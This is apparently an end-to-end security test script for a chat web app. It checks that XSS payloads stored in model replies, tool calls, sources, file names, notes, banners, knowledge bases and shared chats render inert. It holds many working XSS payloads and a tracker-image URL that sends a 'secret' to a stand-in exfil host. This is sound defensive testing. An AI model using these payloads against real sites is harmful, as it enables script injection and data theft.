// security: XSS. Payloads go everywhere an attacker can put text: a model's reply (stored and live, through the
// mock LLM's echo model), sources, tool calls, file names, chat titles, notes, banners, knowledge bases and a shared
// chat opened by another user. Every payload calls `__pwn(...)` if it ever runs; none may.
// Also: images from other sites in a reply wait for a click (no request to the attacker's host before it).
//
//   node atrium/e2e/security/1-xss.mjs http://127.0.0.1:21450
import { launch, signIn, signOut, shots, axe, noSidewaysScroll, finish, apiToken, api, waitFor, sleep } from '../lib.mjs';
import { send } from '../chat-thread/lib/thread.mjs';
import { seedFile } from '../knowledge/helpers.js';
import { SHOTS, EXFIL, armTraps, assertClean, interceptExfil, enableEchoModel, chatBody, signInVia } from './lib/sec.mjs';

const BASE = process.argv[2];
const s = await launch(BASE, { tag: 'security-xss', out: SHOTS });
const { page } = s;
const run = Date.now().toString(36);

const IMG = (n) => `<img src=x onerror=__pwn('${n}')>`;

// Markdown a model (or a page it read) could write. No double quotes: the live test sends it through JSON.
const MD = [
  '## Payloads',
  `${IMG('md-img')} <script>__pwn('md-script')</script> <svg onload=__pwn('md-svg')></svg>`,
  `<a href=javascript:__pwn('md-a')>raw link</a> <iframe src=javascript:__pwn('md-iframe')></iframe>`,
  `[link](javascript:__pwn('md-link')) [upper](JAVASCRIPT:__pwn('md-upper')) [data](data:text/html;base64,PHNjcmlwdD5fX3B3bigxKTwvc2NyaXB0Pg==)`,
  `<javascript:__pwn('autolink')> ![img](javascript:__pwn('md-imgsrc'))`,
  '',
  `[ref]: javascript:__pwn('ref')`,
  '',
  `A [ref] link. Math: $\\href{javascript:__pwn('katex')}{click}$ and $\\htmlStyle{color:red}{x}$ and $\\includegraphics{${EXFIL}/tex.png}$.`,
  '',
  'Sources [1] and [2].',
  '',
  '```html',
  `<script>__pwn('code')</script>`,
  '```',
  '',
  '```"><img src=x onerror=__pwn(\'fence-info\')>',
  'x',
  '```',
  '',
  `| ${IMG('table')} | b |`,
  '|---|---|',
  '| c | d |',
  '',
  `A normal link: [docs](https://example.org/docs).`,
].join('\n');

const TRACKER = `![tracker](${EXFIL}/pixel.png?d=stored-secret)`;

const SOURCES = [
  {
    source: { name: IMG('src-name'), type: 'web_search', urls: [`javascript:__pwn('src-url')`] },
    document: [`<script>__pwn('src-doc')</script> passage`],
    metadata: [{ title: IMG('src-title'), source: `javascript:__pwn('src-meta')` }],
  },
  { source: { name: 'Docs', type: 'web_search' }, document: ['Second passage.'], metadata: [{ title: 'Second " onmouseover="__pwn(1)', source: 'https://example.org/b' }] },
];

const STATUS = [
  {
    action: 'web_search',
    description: 'Searched {{count}} sites',
    urls: [`javascript:__pwn('status-url')`, 'https://example.org/ok'],
    items: [{ link: `javascript:__pwn('status-item')`, title: IMG('status-title'), snippet: IMG('status-snippet') }],
    done: true,
  },
];

const PAYLOAD_CHAT = chatBody(
  `${IMG('title')} payloads`,
  {
    content: `${IMG('user')} <script>__pwn('user-script')</script>`,
    files: [{ type: 'file', id: 'no-such-file', name: `${IMG('user-file')}.txt` }],
  },
  {
    content: `${MD}\n\n${TRACKER}`,
    output: [
      { type: 'function_call', id: 'fc1', call_id: 'fc1', name: IMG('tool-name'), arguments: `{"q": "${IMG('tool-args').replace(/'/g, '\\u0027')}"}`, status: 'completed' },
      { type: 'function_call_output', id: 'fo1', call_id: 'fc1', output: [{ type: 'input_text', text: `<script>__pwn('tool-result')</script>${IMG('tool-result-img')}` }], status: 'completed' },
      { type: 'message', id: 'm1', status: 'completed', role: 'assistant', content: [{ type: 'output_text', text: `${MD}\n\n${TRACKER}` }] },
    ],
    sources: SOURCES,
    statusHistory: STATUS,
    files: [
      { type: 'file', id: 'no-such-file', name: `${IMG('reply-file')}.html` },
      // A same-origin URL that renders HTML must not become an image (or an "Open in new tab" target).
      { type: 'image', url: '/api/v1/files/no-such-file/content/html', name: 'not an image' },
    ],
    embeds: [`<b>embedded</b> <a href=https://example.org target=_top>top</a>`],
    error: { content: `${IMG('error')} the provider failed` },
  },
);

let admin;
const ids = {};
let err;
try {
  await s.step('seed payloads through the API', async () => {
    admin = await apiToken(BASE);
    await enableEchoModel(BASE, admin);
    ids.chat = (await api(BASE, admin, 'POST', '/api/v1/chats/new', PAYLOAD_CHAT)).id;
    ids.spoof = (await api(BASE, admin, 'POST', '/api/v1/chats/new', chatBody('Spoof', 'math', { content: 'A formula $\\hspace{-10em}\\text{SPOOFED NOTICE}$ here.' }))).id;
    ids.echo = (await api(BASE, admin, 'POST', '/api/v1/chats/new', chatBody('Echo chat', 'hello', { content: 'ready' }, 'mock-echo'))).id;
    ids.note = (await api(BASE, admin, 'POST', '/api/v1/notes/create', { title: `${IMG('note-title')} note`, data: { content: { md: MD } } })).id;
    const kb = await api(BASE, admin, 'POST', '/api/v1/knowledge/create', { name: `${IMG('kb-name')} base`, description: `${IMG('kb-desc')} [x](javascript:__pwn('kb-link'))` });
    ids.kb = kb.id;
    await seedFile(BASE, admin, kb.id, `${IMG('kb-file')}.txt`, `<script>__pwn('kb-content')</script> text`);
  });

  await s.step('sign in with the traps armed', async () => {
    await armTraps(page);
    s.exfil = await interceptExfil(page);
    await signIn(s);
    await assertClean(s, 'home');
  });

  await s.step('a stored reply full of payloads renders inert', async () => {
    await s.goto(`/c/${ids.chat}`, { waitFor: '[data-testid="message-assistant"] [data-testid="message-render"]' });
    await page.waitForSelector('.message-render-md .katex', { visible: true, timeout: 20000 });
    await page.waitForSelector('[data-testid="mr-remote-image"]', { visible: true });
    await page.waitForSelector('iframe.message-render-embed');
    await s.idle();
    await sleep(500);
    await assertClean(s, 'stored reply');
    const text = await page.$eval('[data-testid="message-assistant"]', (e) => e.textContent);
    if (!text.includes("<img src=x onerror=__pwn('md-img')>")) throw new Error('raw HTML in the reply should show as text');
    if (await page.$('[data-testid="message-render"] img[src*="content/html"]')) throw new Error('a /content/html URL was used as an image');
    const user = await page.$eval('[data-testid="message-user"]', (e) => e.textContent).catch(() => '');
    if (!user.includes("<script>__pwn('user-script')</script>")) throw new Error(`user turn should show its HTML as text: ${user}`);
    if (s.exfil.length) throw new Error(`the attacker's host was contacted before any click: ${s.exfil.join(', ')}`);
  });

  await s.step('sources and tool calls render inert', async () => {
    await page.click('[data-testid="mr-sources-all"]');
    await page.waitForSelector('[data-testid="mr-sources-panel"]', { visible: true });
    await sleep(300);
    await assertClean(s, 'sources panel');
    await page.keyboard.press('Escape');
    await waitFor(async () => !(await page.$('[data-testid="mr-sources-panel"]')), { what: 'sources panel closed' });
    // Open every collapsed block (tool call arguments and results).
    for (const b of await page.$$('[data-testid="message-assistant"] [aria-expanded="false"]')) await b.click().catch(() => {});
    await sleep(300);
    await assertClean(s, 'tool calls');
  });

  await s.step('an image from another site waits for a click', async () => {
    await page.$eval('[data-testid="mr-remote-image"]', (e) => e.scrollIntoView({ block: 'center' }));
    await shots(s, SHOTS, 'remote-image', {
      prepare: async () => {
        await page.waitForSelector('[data-testid="mr-remote-image"]', { visible: true, timeout: 20000 });
        await page.$eval('[data-testid="mr-remote-image"]', (e) => e.scrollIntoView({ block: 'center' }));
      },
    });
    await page.waitForSelector('[data-testid="mr-remote-image"]', { visible: true, timeout: 20000 });
    await s.idle();
    await axe(s, 'remote image');
    await noSidewaysScroll(s, 'remote image');
    if (s.exfil.length) throw new Error(`the attacker's host was contacted: ${s.exfil.join(', ')}`);
    const label = await page.$eval('[data-testid="mr-remote-image"]', (e) => ({ text: e.textContent, aria: e.getAttribute('aria-label'), title: e.title }));
    if (!/exfil\.atrium\.test/.test(label.text) || !/tracker/.test(label.aria) || !label.title.includes('stored-secret')) throw new Error(`button: ${JSON.stringify(label)}`);
    await page.$eval('[data-testid="mr-remote-image"]', (e) => e.scrollIntoView({ block: 'center' }));
    await page.click('[data-testid="mr-remote-image"]');
    await waitFor(() => s.exfil.some((u) => u.includes('stored-secret')), { what: 'the image loads after the click' });
    await waitFor(() => page.$eval(`.message-render-md img[src^="${EXFIL}"]`, (i) => i.complete && i.naturalWidth === 1).catch(() => false), { what: 'image shown' });
    if (await page.$('[data-testid="mr-remote-image"]')) throw new Error('the button should give way to the image');
    await assertClean(s, 'after showing the image');
  });

  await s.step("math can't paint outside its message (no fake notices over the page)", async () => {
    // A negative space pushes the text left of the message, into the empty gutter of the thread.
    await s.goto(`/c/${ids.spoof}`);
    await page.waitForSelector('[data-testid="message-assistant"] .katex-html', { timeout: 20000 });
    await s.idle();
    const r = await page.evaluate(() => {
      const md = document.querySelector('[data-testid="message-assistant"] .message-render-md');
      const spoof = [...md.querySelectorAll('.katex-html span')].reverse().find((e) => /SPOOFED/.test(e.textContent));
      const box = md.getBoundingClientRect();
      const at = spoof.getBoundingClientRect();
      const x = at.left + 8;
      const hit = document.elementFromPoint(x, at.top + at.height / 2);
      return { startsOutside: x < box.left - 2, hitsMath: !!hit && md.contains(hit), left: at.left, mdLeft: box.left };
    });
    if (!r.startsOutside) throw new Error(`the test formula should start left of its message: ${JSON.stringify(r)}`);
    if (r.hitsMath) throw new Error(`math painted outside its message: ${JSON.stringify(r)}`);
  });

  await s.step('a live reply from the model (echo) renders inert', async () => {
    await s.goto(`/c/${ids.echo}`, { waitFor: '#composer-input' });
    await s.idle();
    const before = s.exfil.length;
    await send(s, `echo ${IMG('live-img')} [l](javascript:__pwn('live-link')) ![t](${EXFIL}/live.png?d=live-secret) $\\href{javascript:__pwn('live-katex')}{k}$`);
    await waitFor(async () => (await page.$$('[data-testid="message-assistant"]')).length === 2, { what: 'second reply' });
    await waitFor(
      () => page.$$eval('[data-testid="message-assistant"]', (els) => els[1].textContent.includes('mock-echo') && !els[1].querySelector('.seam-caret')),
      { timeout: 30000, what: 'echo reply done' },
    );
    await page.waitForSelector('[data-testid="message-assistant"]:nth-of-type(n) [data-testid="mr-remote-image"]');
    await s.idle();
    await sleep(500);
    await assertClean(s, 'live reply');
    if (s.exfil.length !== before) throw new Error(`the live reply contacted the attacker's host: ${s.exfil.slice(before).join(', ')}`);
  });

  await s.step('a chat title with HTML shows as text in the sidebar', async () => {
    await s.goto('/', { waitFor: '[data-testid="sidebar-chat"]' });
    await waitFor(() => page.$$eval('[data-testid="sidebar-chat"]', (els) => els.some((e) => e.textContent.includes("<img src=x onerror=__pwn('title')>"))), { what: 'title as text' });
    await assertClean(s, 'sidebar');
  });

  await s.step('a note preview renders inert', async () => {
    await s.goto(`/notes/${ids.note}`, { waitFor: '[data-testid="notes-preview-toggle"]' });
    await s.idle();
    await page.click('[data-testid="notes-preview-toggle"]');
    await page.waitForSelector('[data-testid="notes-preview"] h2', { visible: true });
    await sleep(300);
    await assertClean(s, 'note preview');
  });

  await s.step('an admin banner renders inert', async () => {
    await api(BASE, admin, 'POST', '/api/v1/configs/banners', {
      banners: [{ id: `x-${run}`, type: 'info', title: IMG('banner-title'), content: MD, dismissible: true, timestamp: Math.floor(Date.now() / 1000) }],
    });
    await s.goto('/', { waitFor: `[data-testid="banner-x-${run}"]` });
    await s.idle();
    await assertClean(s, 'banner');
    await api(BASE, admin, 'POST', '/api/v1/configs/banners', { banners: [] });
  });

  await s.step('a knowledge base and its file names render inert', async () => {
    await s.goto(`/workspace/knowledge/${ids.kb}`, { waitFor: '[data-testid="knowledge-file"]' });
    await s.idle();
    await assertClean(s, 'knowledge base');
    const name = await page.$eval('[data-testid="knowledge-file"]', (e) => e.textContent);
    if (!name.includes("<img src=x onerror=__pwn('kb-file')>")) throw new Error(`file name should show as text: ${name}`);
  });

  await s.step("a shared chat opened by someone else renders inert and shows nothing of its owner", async () => {
    const share = await api(BASE, admin, 'POST', `/api/v1/chats/${ids.chat}/share`);
    const viewer = { name: 'Viewer', email: `viewer-${run}@atrium.test`, password: 'viewer-pass-1' };
    const viewerUser = await api(BASE, admin, 'POST', '/api/v1/auths/add', { ...viewer, role: 'user' });
    await api(BASE, admin, 'POST', `/api/v1/chats/shared/${ids.chat}/access/update`, {
      access_grants: [{ principal_type: 'user', principal_id: viewerUser.id, permission: 'read' }],
    });
    await signOut(s);
    await signInVia(s, '', viewer);
    const paths = [];
    const onRequest = (r) => r.url().startsWith(BASE) && paths.push(new URL(r.url()).pathname);
    page.on('request', onRequest);
    const before = s.exfil.length;
    await s.goto(`/s/${share.share_id}`, { waitFor: '[data-testid="message-render"]' });
    await page.waitForSelector('.message-render-md .katex', { visible: true, timeout: 20000 });
    await page.waitForSelector('[data-testid="mr-remote-image"]', { visible: true });
    await s.idle();
    await sleep(300);
    page.off('request', onRequest);
    await assertClean(s, 'shared chat');
    const body = await page.evaluate(() => document.body.innerText);
    if (body.includes('admin@atrium.test')) throw new Error("the share page shows the owner's email");
    const lookups = paths.filter((p) => /^\/api\/v1\/users\/(?!user\/)/.test(p));
    if (lookups.length) throw new Error(`the share page looked up users: ${lookups.join(', ')}`);
    if (s.exfil.length !== before) throw new Error("opening the share contacted the attacker's host");
    await shots(s, SHOTS, 'shared-payloads', { prepare: () => page.waitForSelector('[data-testid="message-render"]', { visible: true, timeout: 20000 }) });
  });
} catch (e) {
  err = e;
}
await finish(s, err);
